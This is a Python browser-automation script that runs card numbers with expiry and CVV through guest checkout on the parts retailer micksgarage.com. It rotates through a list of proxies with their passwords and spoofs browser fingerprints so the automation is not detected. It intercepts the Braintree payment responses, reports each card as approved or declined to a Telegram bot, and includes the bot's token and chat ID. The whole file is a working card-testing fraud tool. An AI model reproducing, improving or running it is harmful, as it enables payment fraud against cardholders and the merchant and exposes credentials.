#!/usr/bin/env python3
# ============================================================
#  micks_test.py — v43 — dead proxy = slow OR fail
# ============================================================

import os
import json
import time
import asyncio
import httpx
from playwright.async_api import async_playwright

MICKS_URL = "https://www.micksgarage.com"
BASKET_URL = "https://www.micksgarage.com/basket/jfkwlhc79wazxwyuhxrp3"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = [
    "4015770101055658|06|2029|125",
    "5155491603870398|08|2030|369",
    "4311990001658333|01|2027|957",
]

WORKING_PROXIES = [
    "uk-free-proxy.g-w.info:59782:meetthejack:8ohlsid7hlPenEdsAbQ",
    "bul2.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "sp1.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "181.177.75.209:8800:213287:jP3gx6hBPhN",
    "181.177.72.155:8800:213287:jP3gx6hBPhN",
    "181.177.75.83:8800:213287:jP3gx6hBPhN",
    "181.177.75.131:8800:213287:jP3gx6hBPhN",
    "de-free-proxy.g-w.info:59784:smoothysuck:ublIUnbiybkvDfgg",
    "9.236.133.23:45765:valorbotP818i:iTR3ZMI5Efw6",
    "181.177.72.113:8800:213287:jP3gx6hBPhN",
    "pg.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "ca-free-proxy.g-w.info:59785:diehard33:3liubjnixc8456789i",
    "s3.airproxy.io:40502:alphalead:xym7SLXRhS3LBG",
    "us-free-proxy.g-w.info:59781:user3proxyserver:huccuAn_oc7o87hubhjYY",
    "175.29.133.8:5433:799JRELTBPAE:F7BQ7D3EQSQA",
    "179.61.252.128:21300:bryanmopo45082:LybCY3F32",
    "154.9.131.106:45378:matwilland:T68DKKgz7c",
    "102.129.151.204:1103:user205740:8f39bh",
    "23.188.208.26:58049:MamunBoss:Update_Verizon",
    "181.177.72.51:8800:213287:jP3gx6hBPhN",
    "181.177.72.27:8800:213287:jP3gx6hBPhN",
    "181.177.72.65:8800:213287:jP3gx6hBPhN",
    "185.192.124.108:4443:user:passwrd",
    "181.177.75.228:8800:213287:jP3gx6hBPhN",
    "45.145.162.63:58536:nWtrJqsb:RYYEE72Y",
    "103.204.108.142:12345:naveed:Qwerty_123ABC",
    "102.244.78.61:8088",
    "194.33.9.114:64170:nWtrJqsb:RYYEE72Y",
    "102.244.78.61:8087",
    "102.244.78.61:8090",
    "102.244.78.61:8089",
    "102.244.78.61:8081",
    "102.244.78.61:8083",
    "181.177.75.29:8800:213287:jP3gx6hBPhN",
    "5.249.177.8:5433:9T1GYK9U3S2B:SAWF8Y0JHSB0",
    "102.244.78.61:8086",
    "23.188.208.26:58008:MamunBoss:Update_Verizon",
    "102.244.78.61:8084",
    "194.33.9.136:49520:nWtrJqsb:RYYEE72Y",
    "102.244.78.61:8082",
    "9.236.133.5:22663:valorbotP818i:iTR3ZMI5Efw6",
    "135.148.117.75:59813:oldg6k2r:oLdG6k2R",
    "102.244.78.61:8084:kdkayekb:4jfl88kr05ci",
    "ca.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "us-nj.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
]

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro680@gmail.com",
    "confirm_email": "wafabro680@gmail.com",
    "phone": "2013887682",
    "address1": "W45",
    "address2": "W35",
    "address3": "W45",
    "town": "Carifnia",
    "county": "W45",
    "postcode": "W45 E56",
}

BLOCK_DOMAINS = [
    "google-analytics.com", "googletagmanager.com", "doubleclick.net",
    "facebook.net", "facebook.com", "tiktok.com", "klaviyo.com",
    "clarity.ms", "bing.com", "bat.bing.com", "hotjar.com",
    "cloudflareinsights.com", "wonderpush.com", "cookie-script.com",
    "youtube.com", "ytimg.com", "googleadservices.com",
]

SUCCESS_PHRASES = [
    "thank you for your order",
    "thank you for your purchase",
    "order received",
    "order confirmed",
    "order successful",
    "payment successful",
    "payment received",
    "your order has been placed",
    "we've received your order",
    "we have received your order",
]

GUEST_SELECTORS = [
    'button:has-text("Guest Checkout")',
    'button:has-text("Guest checkout")',
    'button:has-text("GUEST CHECKOUT")',
    'button:has-text("Continue as Guest")',
    'a:has-text("Guest Checkout")',
    'a:has-text("Continue as Guest")',
    'div[role="button"]:has-text("Guest")',
]

# thresholds for "slow = dead"
SLOW_GOTO = 15.0        # basket must load within this
SLOW_TOTAL = 70.0       # full card must finish within this

captured = {
    "payment_method_token": None,
    "nonce": None,
    "lookup_response": None,
    "charge_response": None,
    "redirect_url": None,
    "braintree_responses": [],
}

dead_proxies = set()
proxy_stats = {}


def log(msg):
    print(f"[MICKS] {msg}", flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


def parse_proxy_str(s):
    parts = s.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return {"host": host, "port": port, "user": user, "pw": pw}
    elif len(parts) == 2:
        host, port = parts
        return {"host": host, "port": port, "user": None, "pw": None}
    return None


def to_pw_proxy(p):
    return {"server": f"http://{p['host']}:{p['port']}", "username": p.get("user"), "password": p.get("pw")}


def fmt_proxy(p):
    if p.get("user"):
        return f"{p['host']}:{p['port']}:{p['user']}:{p['pw']}"
    return f"{p['host']}:{p['port']}"


INIT_SCRIPT = """
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'languages', {get: () => ['en-GB', 'en']});
Object.defineProperty(navigator, 'platform', {get: () => 'Win32'});

window.__micksCaptured = {
    requests: [],
    charge_response: null,
    lookup_response: null,
    nonce: null,
    payment_method_token: null,
    braintree_responses: [],
};

const _record = (type, method, url, body, status, response) => {
    try {
        window.__micksCaptured.requests.push({
            ts: Date.now(), type, method, url: url.substring(0, 300),
            body: body ? String(body).substring(0, 3000) : null,
            status, response: response ? String(response).substring(0, 3000) : null,
        });
        if (url.includes('braintree') || url.includes('guestbraintreepostpayment')) {
            window.__micksCaptured.braintree_responses.push({
                ts: Date.now(), url: url.substring(0, 300),
                status, response: response ? String(response).substring(0, 3000) : null,
            });
        }
        if (url.includes('/three_d_secure/lookup') && response) {
            window.__micksCaptured.lookup_response = response;
            try {
                const j = JSON.parse(response);
                if (j.paymentMethod) window.__micksCaptured.nonce = j.paymentMethod.nonce;
            } catch(e){}
        }
        if (url.includes('guestbraintreepostpayment') && response) {
            window.__micksCaptured.charge_response = response;
            try {
                const j = JSON.parse(response);
                window.__micksCaptured.payment_method_token = j.PaymentMethodToken;
            } catch(e){}
        }
    } catch(e) {}
};

const _origFetch = window.fetch;
window.fetch = function(...args) {
    const url = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url) || '';
    const method = (args[1] && args[1].method) || 'GET';
    const body = (args[1] && args[1].body) || null;
    return _origFetch.apply(this, args).then(async res => {
        let text = '';
        const ct = res.headers.get('content-type') || '';
        if (ct.includes('json') || ct.includes('text')) {
            try { const clone = res.clone(); text = await clone.text(); } catch(e){}
        }
        _record('FETCH', method, url, body, res.status, text);
        return res;
    });
};

const _origXHR = window.XMLHttpRequest;
function _XHR() {
    const xhr = new _origXHR();
    const open = xhr.open;
    const send = xhr.send;
    xhr.open = function(method, url) {
        xhr.__url = url;
        xhr.__method = method;
        return open.apply(xhr, arguments);
    };
    xhr.send = function(body) {
        xhr.addEventListener('load', function() {
            try {
                _record('XHR', xhr.__method || 'GET', xhr.__url || '', body || null, xhr.status, xhr.responseText);
            } catch(e){}
        });
        return send.apply(xhr, arguments);
    };
    return xhr;
}
window.XMLHttpRequest = _XHR;
"""


def find_charge_in_page_data(page_data):
    if not page_data:
        return None
    reqs = page_data.get("requests") or []
    for r in reversed(reqs):
        url = (r.get("url") or "").lower()
        if "guestbraintreepostpayment" in url and r.get("response"):
            try:
                return json.loads(r["response"])
            except Exception:
                pass
    cr_raw = page_data.get("charge_response")
    if cr_raw:
        try:
            return json.loads(cr_raw) if isinstance(cr_raw, str) else cr_raw
        except Exception:
            pass
    return None


def detect_3ds_anywhere(page_data):
    if not page_data:
        return False
    reqs = page_data.get("requests") or []
    for r in reqs:
        url = (r.get("url") or "").lower()
        if ("cardinalcommerce" in url or "centinelapi" in url
                or "/three_d_secure" in url
                or ("3ds" in url and "lookup" not in url)):
            return True
    return False


def detect_success_in_text(text):
    if not text:
        return None
    t = text.lower()
    for ph in SUCCESS_PHRASES:
        if ph in t:
            return ph
    return None


def extract_result(charge: dict, page_data: dict = None) -> tuple:
    status = error_code = error_msg = None
    source = "none"

    if isinstance(charge, dict) and charge:
        status = charge.get("Status")
        err = charge.get("ErrorDetails") or {}
        error_code = err.get("ErrorCode")
        error_msg = err.get("ErrorMessage")
        source = "charge"

        if not error_msg:
            pr = charge.get("PaymentResponse") or {}
            if pr.get("ProviderStatus"):
                error_msg = pr.get("ProviderStatus")
                source = "charge.PaymentResponse"

        if not error_msg:
            tds = charge.get("ThreeDSecureResponse")
            if tds:
                if isinstance(tds, dict):
                    error_msg = tds.get("ErrorMessage") or tds.get("StatusMessage") or str(tds)[:200]
                else:
                    error_msg = str(tds)[:200]
                source = "charge.ThreeDSecureResponse"

    return status, error_code, error_msg, source


def classify_micks(status, error_code, error_msg):
    if status == 1:
        return "CHARGE — approved"

    raw = (error_msg or "").strip()

    desc = raw
    if "description:" in raw.lower():
        desc = raw.split("Description:", 1)[-1].strip()

    low = desc.lower()

    if low.startswith("gateway rejected:"):
        reason = desc.split(":", 1)[-1].strip()
    else:
        reason = desc

    if reason:
        return f"DECLINED — {reason}"

    if status == 2:
        return f"DECLINED — {raw or 'Declined'}"

    return f"ERROR — {raw or f'Status {status}'}"


async def make_context(browser, proxy_dict):
    ctx = await browser.new_context(
        proxy=to_pw_proxy(proxy_dict),
        user_agent=(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/139.0.0.0 Safari/537.36"
        ),
        viewport={"width": 1280, "height": 900},
        locale="en-GB",
        timezone_id="Europe/London",
        extra_http_headers={"Accept-Language": "en-GB,en;q=0.9"},
    )
    await ctx.add_init_script(INIT_SCRIPT)

    async def block_analytics(route):
        url = route.request.url
        for d in BLOCK_DOMAINS:
            if d in url:
                await route.abort()
                return
        await route.continue_()

    await ctx.route("**/*", block_analytics)
    return ctx


async def test_card(browser, card_full, card_index, total_cards):
    start_time = time.time()

    for k in ("payment_method_token", "nonce", "lookup_response", "charge_response", "redirect_url"):
        captured[k] = None
    captured["braintree_responses"] = []

    cc, mm, yy, cvv = card_full.split("|")
    exp = f"{mm}/{yy[-2:]}"

    parsed = [parse_proxy_str(s) for s in WORKING_PROXIES]
    parsed = [p for p in parsed if p]

    chosen_proxy = None
    ctx = None
    page = None

    for p in parsed:
        proxy_label = fmt_proxy(p)
        if proxy_label in dead_proxies:
            continue
        t0 = time.time()
        try:
            ctx = await make_context(browser, p)
            page = await ctx.new_page()
            resp = await page.goto(BASKET_URL, wait_until="domcontentloaded", timeout=25000)
            status = resp.status if resp else None
            title = await page.title()
            goto_s = time.time() - t0
            if status and status < 400 and "micks" in (title or "").lower():
                if goto_s > SLOW_GOTO:
                    log(f"⚠ slow {proxy_label[:50]} ({goto_s:.1f}s) — dead")
                    dead_proxies.add(proxy_label)
                    try: await ctx.close()
                    except Exception: pass
                    ctx = None; page = None
                    continue
                chosen_proxy = p
                proxy_stats[proxy_label] = {"goto": goto_s}
                log(f"✓ proxy OK: {proxy_label[:60]} ({goto_s:.1f}s)")
                break
            else:
                log(f"⚠ bad page: {status} '{(title or '')[:40]}' — dead")
                dead_proxies.add(proxy_label)
                try: await ctx.close()
                except Exception: pass
                ctx = None; page = None
                continue
        except Exception as e:
            log(f"⚠ proxy err ({proxy_label[:50]}): {str(e)[:80]} — dead")
            dead_proxies.add(proxy_label)
            if ctx:
                try: await ctx.close()
                except Exception: pass
            ctx = None; page = None
            continue

    if not chosen_proxy:
        log("❌ no proxy worked for basket")
        await tg_send_text(f"💳 Card {card_index}: no proxy worked")
        return ("NO_PROXY", time.time() - start_time)

    await tg_send_text(
        f"💳 Card {card_index}/{total_cards}: {cc[-4:]} — start\n"
        f"proxy: {fmt_proxy(chosen_proxy)[:70]}"
    )

    async def on_response(resp):
        url = resp.url
        try:
            if "braintreegateway.com" in url or "braintreepostpayment" in url:
                txt = await resp.text()
                captured["braintree_responses"].append({
                    "url": url[:200], "status": resp.status, "body": txt[:3000],
                })
                if "three_d_secure/lookup" in url:
                    try:
                        j = json.loads(txt)
                        captured["lookup_response"] = j
                        pm = j.get("paymentMethod", {})
                        captured["nonce"] = pm.get("nonce")
                    except Exception:
                        pass
                if "guestbraintreepostpayment" in url:
                    try:
                        captured["charge_response"] = json.loads(txt)
                    except Exception:
                        pass
        except Exception:
            pass

    page.on("response", on_response)

    try:
        try:
            await page.wait_for_selector('button:has-text("Checkout"), a:has-text("Checkout"), button:has-text("Secure Checkout")', timeout=20000)
            log("⏱ checkout button appeared")
        except Exception:
            try:
                await page.wait_for_load_state("networkidle", timeout=15000)
            except Exception:
                pass

        try:
            for sel in ['button:has-text("ACCEPT ALL")', 'button:has-text("Accept All")', 'button:has-text("Accept")']:
                btn = page.locator(sel).first
                if await btn.count() > 0:
                    await btn.click()
                    log("✓ cookie accepted")
                    break
        except Exception:
            pass

        log("changing shipping to Isle of Man")
        try:
            change_btn = page.locator('a:has-text("Change Shipping Country"), button:has-text("Change Shipping Country")').first
            if await change_btn.count() > 0:
                await change_btn.click()
                await page.wait_for_timeout(800)

                selected = await page.evaluate("""() => {
                    const sels = document.querySelectorAll('select');
                    for (const s of sels) {
                        if (s.name && s.name.toLowerCase().includes('phone')) continue;
                        for (const o of s.options) {
                            if (o.text.includes('Isle of Man')) {
                                s.value = o.value;
                                s.dispatchEvent(new Event('change', {bubbles: true}));
                                return true;
                            }
                        }
                    }
                    return false;
                }""")
                if selected:
                    log("✓ Isle of Man selected (shipping)")
                    await page.wait_for_timeout(400)

                confirm = page.locator('button:has-text("Confirm"), button:has-text("Save"), button:has-text("Update")').first
                if await confirm.count() > 0:
                    await confirm.click()
                    await page.wait_for_timeout(800)
        except Exception as e:
            log(f"shipping change err: {e}")

        log("clicking Checkout")
        try:
            checkout_btn = page.locator('button:has-text("Checkout"), a:has-text("Checkout"), button:has-text("Secure Checkout")').first
            await checkout_btn.wait_for(state="visible", timeout=6000)
            await checkout_btn.click()
        except Exception:
            pass

        try:
            await page.wait_for_load_state("domcontentloaded", timeout=10000)
        except Exception:
            pass

        log("clicking Guest Checkout")
        guest_clicked = False
        for attempt in (1, 2):
            for sel in GUEST_SELECTORS:
                try:
                    btn = page.locator(sel).first
                    try:
                        await btn.wait_for(state="visible", timeout=5000 if attempt == 1 else 3000)
                        await btn.click(timeout=3000)
                        guest_clicked = True
                        log(f"✓ guest via {sel} (attempt {attempt})")
                        break
                    except Exception:
                        continue
                except Exception:
                    continue
            if guest_clicked:
                break
            if attempt == 1:
                log("↻ guest not found — waiting 4s, JS scan")
                await page.wait_for_timeout(4000)
                try:
                    found = await page.evaluate("""() => {
                        const all = document.querySelectorAll('button, a, div[role="button"], span');
                        for (const el of all) {
                            const t = (el.innerText || '').toLowerCase();
                            if (t.includes('guest') && (t.includes('checkout') || t.includes('continue'))) {
                                el.scrollIntoView();
                                el.click();
                                return el.innerText.slice(0, 60);
                            }
                        }
                        return null;
                    }""")
                    if found:
                        guest_clicked = True
                        log(f"✓ guest via JS scan: '{found}'")
                        break
                except Exception:
                    pass

        if not guest_clicked:
            bad_label = fmt_proxy(chosen_proxy)
            log(f"❌ guest not found — dead: {bad_label[:60]}")
            dead_proxies.add(bad_label)
            await tg_send_text(
                f"💳 Card {card_index}: Guest Checkout not found\n"
                f"dead proxy: {bad_label[:70]}"
            )
            return ("GUEST_CHECKOUT_NOT_FOUND", time.time() - start_time)

        log("filling form")
        try:
            await page.wait_for_selector('#guest-first-name-input', timeout=10000)
        except Exception:
            log("⚠ form didn't appear within 10s")

        async def fill_by_id(elem_id, value):
            try:
                loc = page.locator(f'#{elem_id}').first
                if await loc.count() > 0:
                    await loc.scroll_into_view_if_needed()
                    await loc.click()
                    await loc.fill("")
                    await loc.type(value, delay=10)
                    log(f"✓ filled #{elem_id}")
                    return True
            except Exception:
                pass
            return False

        await fill_by_id('guest-first-name-input', CUSTOMER['first_name'])
        await fill_by_id('guest-last-name-input', CUSTOMER['last_name'])
        await fill_by_id('guest-email-input', CUSTOMER['email'])
        await fill_by_id('guest-confirm-email-input', CUSTOMER['confirm_email'])
        await fill_by_id('guest-phone-input', CUSTOMER['phone'])

        await fill_by_id('delivery-address-1', CUSTOMER['address1'])
        await fill_by_id('delivery-address-2', CUSTOMER['address2'])
        await fill_by_id('delivery-address-3', CUSTOMER['address3'])
        await fill_by_id('delivery-town', CUSTOMER['town'])
        await fill_by_id('delivery-county', CUSTOMER['county'])
        await fill_by_id('delivery-post-code', CUSTOMER['postcode'])

        try:
            selected = await page.evaluate("""() => {
                const sels = document.querySelectorAll('select');
                for (const s of sels) {
                    if (s.name && s.name.toLowerCase().includes('phone')) continue;
                    for (const o of s.options) {
                        if (o.text.includes('Isle of Man')) {
                            s.value = o.value;
                            s.dispatchEvent(new Event('change', {bubbles: true}));
                            return true;
                        }
                    }
                }
                return false;
            }""")
            if selected:
                log("✓ checkout country = Isle of Man")
        except Exception as e:
            log(f"checkout country err: {e}")

        log("clicking Card option")
        try:
            await page.locator('.braintree-option__card').first.click(timeout=5000)
            log("✓ Card clicked")
        except Exception as e:
            log(f"⚠ .braintree-option__card err: {e}")

        try:
            await page.wait_for_selector('iframe[name="braintree-hosted-field-number"]', timeout=8000)
            log("⏱ card iframe appeared")
        except Exception:
            log("⚠ card iframe not seen in 8s")

        log("filling card via braintree-hosted-field iframes")

        async def fill_braintree_field(field_name, value, label):
            try:
                fl = page.frame_locator(f'iframe[name="braintree-hosted-field-{field_name}"]')
                inp = fl.locator('input').first
                await inp.wait_for(state="visible", timeout=6000)
                await inp.click(timeout=3000)
                await inp.fill("")
                await inp.type(value, delay=35)
                log(f"✓ {label}")
                return True
            except Exception as e:
                log(f"⚠ {label} frame_locator failed: {e}")

            try:
                fl = page.frame_locator(f'iframe[id^="braintree-hosted-field-{field_name}"]')
                inp = fl.locator('input').first
                await inp.wait_for(state="visible", timeout=3000)
                await inp.click(timeout=2000)
                await inp.fill("")
                await inp.type(value, delay=35)
                log(f"✓ {label} (id fallback)")
                return True
            except Exception as e:
                log(f"⚠ {label} id fallback failed: {e}")

            for frame in page.frames:
                if field_name in frame.url.lower() or "braintree" in frame.url.lower():
                    try:
                        inp = frame.locator('input').first
                        if await inp.count() > 0:
                            await inp.click(timeout=2000)
                            await inp.fill("")
                            await inp.type(value, delay=35)
                            log(f"✓ {label} (frame scan)")
                            return True
                    except Exception:
                        continue

            log(f"⚠ {label} not found")
            return False

        await fill_braintree_field("number", cc, "CardNumber")
        await fill_braintree_field("expiration", exp, "Expiration")
        await fill_braintree_field("cvv", cvv, "CVV")

        log("checking terms")
        try:
            checkboxes = page.locator('input[type="checkbox"]')
            cb_count = await checkboxes.count()
            for i in range(cb_count):
                cb = checkboxes.nth(i)
                try:
                    label_txt = await cb.evaluate("""(el) => {
                        let txt = '';
                        if (el.labels && el.labels.length) txt = el.labels[0].innerText;
                        if (!txt && el.parentElement) txt = el.parentElement.innerText;
                        return (txt || '').toLowerCase();
                    }""")
                    if any(k in label_txt for k in ['terms', 'condition', 'agree', 'accept', 'policy']):
                        is_checked = await cb.is_checked()
                        if not is_checked:
                            await cb.scroll_into_view_if_needed()
                            await cb.click(force=True)
                        log("✓ terms checked")
                        break
                except Exception:
                    continue
        except Exception as e:
            log(f"terms err: {e}")

        log("clicking Place Order")
        try:
            place_btn = page.locator('#cardSubmission').first
            await place_btn.scroll_into_view_if_needed()
            await place_btn.click()
            log("✓ Place Order clicked")
        except Exception as e:
            log(f"place order err: {e}")

        log("polling for charge (adaptive ticks)...")
        page_data = None
        charge = None
        saw_3ds = False
        success_hit = None
        tick = 0
        while tick < 12:
            wait_s = 2 if tick < 5 else 5
            await page.wait_for_timeout(wait_s * 1000)
            tick += 1
            try:
                page_data = await page.evaluate("() => window.__micksCaptured || null")
                found = find_charge_in_page_data(page_data)
                if found:
                    charge = found
                    captured["charge_response"] = found
                    log(f"✓ charge captured at tick {tick}")
                    break

                try:
                    body_text = await page.evaluate("() => document.body ? document.body.innerText : ''")
                    hit = detect_success_in_text(body_text)
                    if hit:
                        success_hit = hit
                        log(f"✓ success text '{hit}' at tick {tick}")
                        break
                except Exception:
                    pass

                if not saw_3ds and detect_3ds_anywhere(page_data):
                    saw_3ds = True
                    log(f"↻ 3DS detected at tick {tick}")

                if page_data and page_data.get("lookup_response") and not captured["lookup_response"]:
                    lr = page_data["lookup_response"]
                    captured["lookup_response"] = json.loads(lr) if isinstance(lr, str) else lr
            except Exception:
                pass

        await page.wait_for_timeout(800)
        elapsed = time.time() - start_time

        # if card took too long — mark proxy dead
        if elapsed > SLOW_TOTAL:
            label = fmt_proxy(chosen_proxy)
            dead_proxies.add(label)
            log(f"⚠ card took {elapsed:.1f}s > {SLOW_TOTAL}s — dead: {label[:60]}")

        if charge:
            status, ec, emsg, source = extract_result(charge, page_data)
            result = classify_micks(status, ec, emsg)
            log(f"CARD {card_index} RESULT: {result} ({elapsed:.1f}s) src={source}")
            await tg_send_text(
                f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
                f"Status: {status} | ErrorCode: {ec} | Time: {elapsed:.1f}s | src: {source}\n"
                f"Msg: {(emsg or '')[:150]}"
            )
            return (result, elapsed)

        if success_hit:
            result = "CHARGE — approved (success page)"
            log(f"CARD {card_index} RESULT: {result} ({elapsed:.1f}s) src=page_text")
            await tg_send_text(
                f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
                f"phrase: '{success_hit}' | Time: {elapsed:.1f}s | src: page_text"
            )
            return (result, elapsed)

        if saw_3ds:
            result = "DECLINED — 3DS Failed (no callback)"
            log(f"CARD {card_index}: {result} ({elapsed:.1f}s)")
            await tg_send_text(
                f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
                f"Time: {elapsed:.1f}s | 3DS seen, no charge"
            )
            return (result, elapsed)

        bt = (page_data or {}).get("braintree_responses") or []
        bt_urls = [b.get("url", "")[:60] for b in bt[-5:]]
        result = "NO_RESPONSE — timeout"
        log(f"CARD {card_index}: {result} ({elapsed:.1f}s) bt={bt_urls}")
        await tg_send_text(
            f"💳 Card {card_index}/{total_cards}: {cc[-4:]} → {result}\n"
            f"Time: {elapsed:.1f}s | bt_urls: {bt_urls}"
        )
        return (result, elapsed)

    finally:
        if ctx:
            try:
                await ctx.close()
            except Exception:
                pass


async def main():
    await tg_send_text(f"🚀 Micks v43 — dead = slow OR fail")
    log("start")

    results = []

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
            ],
        )
        try:
            for idx, card in enumerate(TEST_CARDS, 1):
                try:
                    result, elapsed = await test_card(browser, card, idx, len(TEST_CARDS))
                    results.append((card[-4:], result, elapsed))
                except Exception as e:
                    log(f"card {idx} exception: {e}")
                    results.append((card[-4:], f"EXCEPTION: {e}", 0.0))

            lines = ["=== FINAL SUMMARY ==="]
            for last4, result, elapsed in results:
                lines.append(f"• {last4}: {result} ({elapsed:.1f}s)")
            lines.append(f"dead proxies: {len(dead_proxies)}")
            summary = "\n".join(lines)
            log(summary)
            await tg_send_text(summary)

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
